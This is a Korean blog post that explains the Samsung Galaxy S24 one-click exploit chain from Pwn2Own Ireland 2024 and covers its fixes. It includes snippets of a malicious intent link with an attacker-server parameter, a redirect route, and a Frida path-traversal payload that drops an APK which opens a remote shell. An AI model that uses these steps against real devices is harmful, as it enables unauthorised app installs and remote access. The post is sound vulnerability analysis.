+++
date = '2026-03-01T16:56:12+09:00'
draft = false
title = '[Review] Samsung Galaxy S24 1-click exploit chain 분석 (Pwn2Own Ireland 2024)'
summary = "링크를 한 번 눌렀을 뿐인데 설치한 적 없는 앱이 실행되는 과정을 따라가며, 대부분 심각도가 높지 않은 취약점 다섯 개가 앱 설치까지 이어진 이유를 분석"
toc = true
tags = ["Samsung", "Pwn2Own", "WebView", "Deeplink", "Path Traversal"]
url = '/review/review-samsung-galaxy-s24---pwn2own-ireland-2024-white-paper-분석/'
+++

---

## 들어가며

안드로이드 휴대폰에서 인터넷으로 받은 APK를 설치하려면, 출처를 알 수 없는 앱의 설치를 설정에서 직접 허용하고 설치 버튼까지 눌러야 한다.  
번거롭긴 하지만, 이 과정이 있으니 나도 모르게 앱이 설치되는 일은 없을 것 같다.

그런데 2024년 10월 해킹 대회 Pwn2Own Ireland에서 Galaxy S24를 상대로 성공한 공격에서는, 링크를 한 번 누르자 약 30초 만에 설치한 적 없는 앱이 설치되고 실행까지 되었다.

이 공격에는 취약점 다섯 개가 사용되었다. 하지만 삼성이 매긴 심각도를 찾아보면 [넷은 `Moderate`](https://security.samsungmobile.com/serviceWeb.smsb?year=2024&month=12)이고, [`High`는 하나](https://security.samsungmobile.com/securityUpdate.smsb?year=2024&month=12)뿐이다.

> “하나씩 보면 대부분 그렇게 심각하지 않은데, 어떻게 앱을 설치하고 실행하는 데까지 이어졌을까?”

당시 나는 모바일 시나리오 모의해킹 프로젝트를 진행하고 있었고, 무심코 지나치기 쉬운 앱들의 사소한 취약점이 이어져 심각한 문제가 된 사례라는 점에 관심이 갔다.  
이번 글에서는 이 공격에 성공한 NCC Group의 Ken Gannon이 공개한 [백서](https://www.nccgroup.com/media/vodcuxpw/samsung-galaxy-s24-whitepaper.pdf)를 따라 그 과정을 살펴본다.

---

## Gaming Hub의 주소 검사

피해자가 누르는 링크는 다음과 같은 구조이다.

```text
intent://com.samsung.android.game.gamehome/gmp
  ?url=https://us.mcsvc.samsung.com.<redacted>.com?yayattackeryay=<attackerServer>
  #Intent;scheme=gamelauncher;end
```

안드로이드에서는 다른 앱에 화면을 열어 달라고 요청할 때 [Intent](https://developer.android.com/guide/components/intents-filters?hl=ko)를 사용하며, `intent://`는 이 요청을 [링크로 적은 형식](https://developer.chrome.com/docs/android/intents)이다.  
이 링크를 누르면 삼성 휴대폰에서 게임을 모아 보여 주는 앱인 Gaming Hub가 열리고, `url`에 적힌 주소를 앱 안의 WebView에 띄운다.

링크에 적힌 주소를 아무거나 열면 위험하므로, Gaming Hub에도 주소를 검사하는 코드가 있었다. 백서에 실린 코드에서 핵심만 정리하면 다음과 같다.

```java
// 주소 검사를 통과하면 자바스크립트를 켠다
if (s0().F(url)) {
    webView.getSettings().setJavaScriptEnabled(true);
}

// 페이지를 연다
webView.loadUrl(url);
```

`F()`는 주소가 정해진 문자열로 시작하는지 확인하는데, 그중에는 `https://us.mcsvc.samsung.com`처럼 끝에 `/`가 없는 것이 있었다.  
`/` 하나가 없으면 무엇이 달라지는지 확인해 보면 다음과 같다.

```js
const url = "https://us.mcsvc.samsung.com.attacker.example/";

url.startsWith("https://us.mcsvc.samsung.com");   // true
url.startsWith("https://us.mcsvc.samsung.com/");  // false

new URL(url).hostname;  // us.mcsvc.samsung.com.attacker.example
```

삼성의 주소로 시작하지만, 실제로는 `attacker.example`의 하위 도메인이다.  
도메인을 가진 사람은 그 앞에 어떤 이름이든 붙일 수 있으므로, 공격자는 이런 주소를 만들어 검사를 통과할 수 있다(CVE-2024-49418).

그렇다면 끝에 `/`만 붙어 있었어도 공격자의 페이지를 막을 수 있었을까?  
위 코드를 다시 보면 그렇지 않다. 검사 결과는 자바스크립트를 켤지 정하는 데만 쓰이고, 검사를 통과하지 못한 페이지도 그대로 열린다(CVE-2024-49419).

![Gaming Hub 안에서 us.mcsvc.samsung.com으로 시작하는 공격자의 주소가 열리고 알림창이 뜬 화면](images/gaming-hub.png)

*그림 1. Gaming Hub 안에서 열린 공격자의 페이지. 출처: [NCC Group](https://www.nccgroup.com/media/vodcuxpw/samsung-galaxy-s24-whitepaper.pdf)*

이렇게 공격자의 페이지가 Gaming Hub 안에서 열리고, 자바스크립트까지 실행된다.

---

## 웹페이지가 다른 앱을 열 수 있을까?

하지만 앱 안에서 열렸더라도 결국은 웹페이지이다.  
게다가 안드로이드는 [샌드박스](https://source.android.com/docs/security/app-sandbox?hl=ko)로 앱을 하나씩 분리해 두어, 한 앱이 다른 앱의 데이터를 마음대로 읽을 수 없다. 그렇다면 Gaming Hub 안에 열린 페이지는 다른 앱에 아무것도 할 수 없는 걸까?

데이터는 분리되어 있지만, 앱들이 완전히 단절되어 있는 것은 아니다. 메신저에서 지도 링크를 누르면 지도 앱이 열리듯, 앱은 Intent를 보내 다른 앱의 화면을 열 수 있다.  
이때 열 수 있는 것은 [`exported`](https://developer.android.com/privacy-and-security/risks/android-exported?hl=ko) 속성으로 외부에 공개된 화면이다.

Gaming Hub의 WebView에는 페이지가 다른 주소로 이동하기 전에 그 주소를 확인하는 코드가 있었다. 여기서도 핵심만 정리하면 다음과 같다.

```java
public boolean shouldOverrideUrlLoading(WebView view, WebResourceRequest request) {
    Uri url = request.getUrl();
    if ("intent".equalsIgnoreCase(url.getScheme())) {
        Intent intent = Intent.parseUri(url.toString(), 0);
        startActivity(intent);
        return true;
    }
    ...
}
```

이동할 주소가 `intent://`로 시작하면, 거기에 적힌 Intent를 꺼내 그대로 실행한다. 어떤 앱의 어떤 화면을 여는지는 확인하지 않는다(CVE-2024-49420).  
따라서 공격자의 페이지가 자신의 서버로 이동하고, 서버가 이를 `intent://` 주소로 리다이렉트하면 원하는 화면이 열린다.

```python
@app.route('/yaylaunchshareliveyay')
def yaylaunchshareliveyay():
    return redirect("intent://#Intent;component=com.samsung.android.app.sharelive/.presentation.main.MainActivity;end;", code=302)
```

`component`에는 열고 싶은 앱과 화면의 이름을 적는다. 위 코드가 여는 것은 삼성의 파일 공유 앱인 Quick Share의 메인 화면이다.

`shouldOverrideUrlLoading()`이 `true`를 반환하면 WebView는 [이동을 중단하므로](https://developer.android.com/reference/android/webkit/WebViewClient#shouldOverrideUrlLoading(android.webkit.WebView,%20android.webkit.WebResourceRequest)), 공격자의 페이지는 Gaming Hub에 그대로 남는다. 백서에 따르면 Quick Share가 앞에 떠 있는 동안에도 Gaming Hub는 뒤에서 계속 다른 앱의 화면을 열 수 있었다.  
즉, 공격자의 페이지는 샌드박스를 깨지 않고도 Gaming Hub를 통해 다른 앱의 공개된 화면을 차례로 열 수 있다.

---

## 앱을 대신 설치해 주는 앱

그런데 다른 앱의 화면을 열 수 있다고 해서 새로운 앱이 설치되지는 않는다. 설치 화면을 띄우더라도 설치 버튼은 사용자가 눌러야 한다.

하지만 새 갤럭시로 바꾸면서 Smart Switch로 데이터를 옮겨 본 적이 있다면, 예전 휴대폰에 있던 앱들이 새 휴대폰에 설치되는 것을 봤을 것이다. 그때 앱마다 설치 버튼을 누르지는 않았다.  
이 설치를 돕는 것이 Smart Switch와 함께 동작하는 Smart Switch Agent이다. 즉, 사용자가 버튼을 누르지 않아도 앱을 설치할 수 있는 앱이 이미 휴대폰 안에 있는 것이다.

공격에 사용된 것은 이 앱의 `SsmUpdateCheckActivity` 화면이다. 외부에 공개되어 있지만 아무 앱이나 열 수는 없고, 정해진 권한을 가진 앱만 열 수 있다.  
그런데 두 앱의 매니페스트를 나란히 놓고 보면, Gaming Hub가 바로 그 권한을 가지고 있었다.

```xml
<!-- Smart Switch Agent -->
<activity
    android:name="com.sec.android.easyMover.Agent.ui.SsmUpdateCheckActivity"
    android:permission="com.wssnps.permission.COM_WSSNPS"
    android:exported="true" ... >

<!-- Gaming Hub -->
<uses-permission android:name="com.wssnps.permission.COM_WSSNPS"/>
```

이 화면을 열면서 `ssm_uri`에 파일의 위치를 적으면, Smart Switch Agent는 그 파일을 `SmartSwitchMobile.apk`라는 이름으로 복사한 뒤 자동으로 설치한다.  
이름으로 보아 Smart Switch 앱을 업데이트하기 위한 기능으로 추측되지만, 가져온 파일이 정말 삼성이 서명한 앱인지는 확인하지 않았다(CVE-2024-49413). 다섯 취약점 가운데 유일하게 심각도가 `High`인 것이 이 취약점이다.

즉, APK를 피해자의 휴대폰에 넣고 그 위치만 알려 주면, 설치는 Smart Switch Agent가 대신 해 준다.

---

## GPUWatch 폴더를 거치는 이유

그렇다면 APK를 다운로드 폴더에 저장하게 만들고, 그 경로를 `ssm_uri`에 적으면 되지 않을까?

하지만 Smart Switch Agent에는 다운로드 폴더가 있는 `/storage/emulated/0`을 읽을 권한이 없었다.  
대신 `ssm_uri`에는 `content://`로 시작하는 주소를 적을 수 있다. 이는 앱이 자신의 데이터를 다른 앱에 넘겨줄 때 사용하는 [Content Provider](https://developer.android.com/guide/topics/providers/content-providers?hl=ko)의 주소이다. Smart Switch Agent가 직접 읽지 못하는 파일이라도, 대신 읽어서 넘겨주는 앱이 있으면 된다는 뜻이다.

여기에 사용된 앱이 [GPUWatch](https://developer.samsung.com/galaxy-gamedev/gpuwatch.html)이다.  
개발자가 앱의 GPU 사용량을 화면에서 확인할 때 쓰는 도구여서 앱 설치와는 상관이 없어 보이지만, 자신의 폴더에 있는 파일을 넘겨주는 Content Provider가 외부에 공개되어 있었다.

```text
content://com.samsung.gpuwatchapp.HtmlDumpProvider/yay.apk
  → /storage/emulated/0/GPUWatch_Dump/html/yay.apk
```

이제 `ssm_uri`에 위 주소를 적으면 설치가 된다. 단, 그 전에 APK가 정확히 이 폴더에 들어 있어야 한다.

---

## Quick Share로 파일 넣기

갤럭시끼리 파일을 주고받을 때 Quick Share를 사용하면, 보내는 쪽이 띄운 QR 코드를 찍어 파일을 받을 수 있다.

![보내는 휴대폰의 Quick Share에 파일을 받을 수 있는 QR 코드와 링크가 표시된 화면](images/quick-share-qr.png)

*그림 2. 보내는 쪽의 휴대폰에 표시된 QR 코드. 출처: [NCC Group](https://www.nccgroup.com/media/vodcuxpw/samsung-galaxy-s24-whitepaper.pdf)*

QR 코드에는 `https://qr.quickshare.samsungcloud.com/`으로 시작하는 주소가 들어 있다. 삼성 휴대폰으로 이를 찍으면 Quick Share의 `QrCodeAppLinkActivity`가 열리고, 근처에 있는 보내는 쪽의 휴대폰에 연결해 파일을 바로 받는다.  
이때 파일을 받을 것인지 다시 묻지는 않는다. 사용자가 직접 QR 코드를 찍었으니 다시 물을 필요가 없다고 본 것으로 추측된다.

그런데 QR 코드를 찍지 않고 이 화면만 열면 어떻게 될까?

```text
intent://qr.quickshare.samsungcloud.com/<shareCode>
  #Intent;component=com.samsung.android.app.sharelive/com.samsung.android.app.sharelive.presentation.applink.QrCodeAppLinkActivity;scheme=https;end;
```

공격자가 자신의 휴대폰에서 만든 QR 코드의 값을 `<shareCode>`에 넣어 이 화면을 열면, 피해자의 휴대폰은 QR 코드를 찍었을 때와 똑같이 파일을 받는다.  
QR 코드를 찍었을 때 열리려면 외부에 공개되어야 하는 화면이므로, 백서에서도 이 단계는 다섯 취약점에 포함하지 않고 “It’s not a bug, it’s a feature”라고 적었다.

### 저장 위치 바꾸기

이렇게 받은 파일은 `/storage/emulated/0/Download/Quick Share/`에 저장된다. 공격자에게 필요한 GPUWatch의 폴더와는 다른 곳이다.

Quick Share는 파일을 보내기 전에 JSON 메시지 두 개를 먼저 보낸다. 첫 번째 메시지에는 파일을 암호화해서 보내는 기능을 사용하는지 나타내는 `IsPrivateShare`가 있고, 두 번째 메시지에는 파일의 이름 `Name`과 경로 `Path`가 있다.  
받는 쪽은 원래 이름과 경로에서 특수문자를 걸러 내지만, `IsPrivateShare`가 `true`이면 이 과정을 건너뛰고 받은 값을 그대로 사용했다(CVE-2024-49421).

이 값들은 모두 보내는 쪽이 정한다. 따라서 공격자는 루팅한 자신의 휴대폰에서 Frida로 메시지를 바꿔 보내기만 하면 된다.

```js
if (a.has("IsPrivateShare")) {
    a.put("IsPrivateShare", true)
}
if (a.has("Path")) {
    a.put("Path", "/../../../../../../GPUWatch_Dump/html/")
}
```

`../`로 원래 저장할 폴더를 벗어나는 [Path Traversal](/lab/portswigger-path-traversal/)이다. 피해자의 휴대폰에서 GPUWatch의 폴더를 열어 보면 APK가 들어와 있다.

```text
e1s:/storage/emulated/0 # ls ./GPUWatch_Dump/html/
yay.apk
```

---

## 링크를 누른 뒤 30초

필요한 것이 모두 모였다. 실제 공격에서는 공격자의 페이지가 타이머를 걸어 두고 다음 순서로 화면을 연다.

![공격자의 페이지가 열리면 바로 Quick Share를 열고, 2초 뒤 QR 코드 주소로 APK를 받고, 15초 뒤 Smart Switch Agent로 설치하고, 30초 뒤 설치된 앱을 여는 순서](images/timeline.svg)

*그림 3. 공격자의 페이지가 여는 화면과 그 결과.*

이렇게 설치된 앱은 모바일 보안 점검 도구인 [drozer](https://github.com/ReversecLabs/drozer)를 고친 것으로, 실행되면 외부에서 접속할 수 있는 셸을 연다. 공격자가 셸에 접속해 `id`를 실행한 결과는 다음과 같다.

```text
uid=10356(u0_a356) gid=10356(u0_a356) ...
context=u:r:untrusted_app_32:s0:c100,c257,c512,c768
```

그렇다면 이제 휴대폰 전체가 공격자의 것이 된 걸까?  
`untrusted_app`은 일반 앱에 기본으로 붙는 [SELinux 타입](https://source.android.com/docs/security/features/selinux/concepts?hl=ko)이다. 즉, 공격자가 얻은 것은 일반 앱 하나의 권한이고 샌드박스는 그대로이므로, 카카오톡 대화 같은 다른 앱의 데이터를 바로 읽을 수는 없다.

공격할 수 있는 상황도 제한적이다. 공격자의 휴대폰이 피해자의 블루투스 범위 안에 있어야 하고, 그 휴대폰에서 만든 QR 코드의 값도 서버에 미리 넣어 두어야 한다.  
이처럼 아무에게나 통하는 공격은 아니지만, 가까이 있는 사람을 노린다면 충분히 심각하다고 생각한다. 링크를 한 번 누른 것만으로 설치를 허용하고 버튼을 누르는 과정이 모두 생략되고, 공격자가 고른 앱이 실행되기 때문이다.

---

## 대응 방안

삼성은 CVE-2024-49413을 2024년 12월 [보안 업데이트](https://security.samsungmobile.com/securityUpdate.smsb?year=2024&month=12)로 수정했고, 나머지 넷은 각 앱의 업데이트로 수정했다. 따라서 사용자는 시스템과 앱을 모두 업데이트해야 한다.

| 취약점 | 앱 | 심각도 | 수정된 버전 |
| --- | --- | --- | --- |
| CVE-2024-49418 | Gaming Hub | Moderate | 6.1.03.4 (한국), 7.1.02.4 (글로벌) |
| CVE-2024-49419 | Gaming Hub | Moderate | 6.1.03.4 (한국), 7.1.02.4 (글로벌) |
| CVE-2024-49420 | Gaming Hub | Moderate | 6.1.04.6 (한국), 7.1.03.7 (글로벌) |
| CVE-2024-49421 | Quick Share Agent | Moderate | 3.5.14.47 (Android 12), 3.5.19.41 (Android 13), 3.5.19.42 (Android 14) |
| CVE-2024-49413 | Smart Switch Agent | High | 2024년 12월 보안 업데이트 |

### 웹페이지가 열 수 있는 화면 제한하기

주소를 검사할 때는 문자열의 앞부분이 아닌 도메인 전체를 비교하고, 검사를 통과하지 못한 페이지는 열지 않아야 한다.

WebView에서 `intent://` 주소를 처리할 때도 열 수 있는 화면을 제한해야 한다.  
예를 들어 Chrome은 `BROWSABLE`로 선언된 화면만 열고, 사용자가 직접 누르지 않은 `intent://` 주소는 [실행하지 않는다](https://developer.chrome.com/docs/android/intents). 타이머로 화면을 차례로 여는 이번 공격은 Chrome이었다면 통하지 않았을 가능성이 높다.

### 다른 기기나 앱에서 받은 값 확인하기

파일을 저장할 때는 `../`까지 해석한 최종 경로가 정해진 폴더 안에 있는지 확인해야 한다. `IsPrivateShare`처럼 보내는 쪽이 정하는 값에 따라 검사를 건너뛰어서도 안 된다.

사용자 대신 앱을 설치하는 기능이라면, 파일을 어디서 받았든 설치하기 전에 서명을 확인해야 한다.

---

## 마치며

다섯 취약점 중 하나만으로 링크 한 번에 앱을 설치할 수 있는 것은 없었다.  
주소 검사를 통과해도 웹페이지가 열릴 뿐이고, 다른 앱의 화면을 열 수 있어도 설치할 파일이 없었으며, 파일을 보내더라도 Smart Switch Agent가 받아 올 수 있는 폴더에 넣어야 했다. 이렇게 하나씩 부족한 부분을 다른 취약점이 채워 주면서 앱 설치까지 이어졌다.

그래도 남는 빈 곳은 취약점으로 분류되지 않은 기능이 채웠다. QR 코드로 파일을 받는 기능과, 다른 앱에 파일을 넘겨주는 기능이다.  
하나씩 보면 어느 앱에나 있을 수 있겠다 싶은 것들인데, 이를 연결해 앱 설치까지 이어 간 체이닝 자체가 흥미로웠다.

삼성이 매긴 심각도는 취약점 하나하나에 대한 것이어서, 이렇게 이어졌을 때의 결과까지는 드러나지 않는다.  
심각도가 낮아 뒤로 미뤄 둔 취약점이라도, 같은 휴대폰에 있는 다른 앱과 연결되면 어떤 결과로 이어질 수 있는지 함께 살펴볼 필요가 있다고 생각한다.

---

> 참고자료  
> https://www.nccgroup.com/media/vodcuxpw/samsung-galaxy-s24-whitepaper.pdf  
> https://www.zerodayinitiative.com/blog/2024/10/23/pwn2own-ireland-2024-day-two-results  
> https://security.samsungmobile.com/serviceWeb.smsb?year=2024&month=12  
> https://security.samsungmobile.com/securityUpdate.smsb?year=2024&month=12  
> https://developer.chrome.com/docs/android/intents  
> https://developer.android.com/guide/components/intents-filters?hl=ko  
> https://developer.android.com/privacy-and-security/risks/android-exported?hl=ko  
> https://developer.android.com/guide/topics/providers/content-providers?hl=ko  
> https://source.android.com/docs/security/app-sandbox?hl=ko  
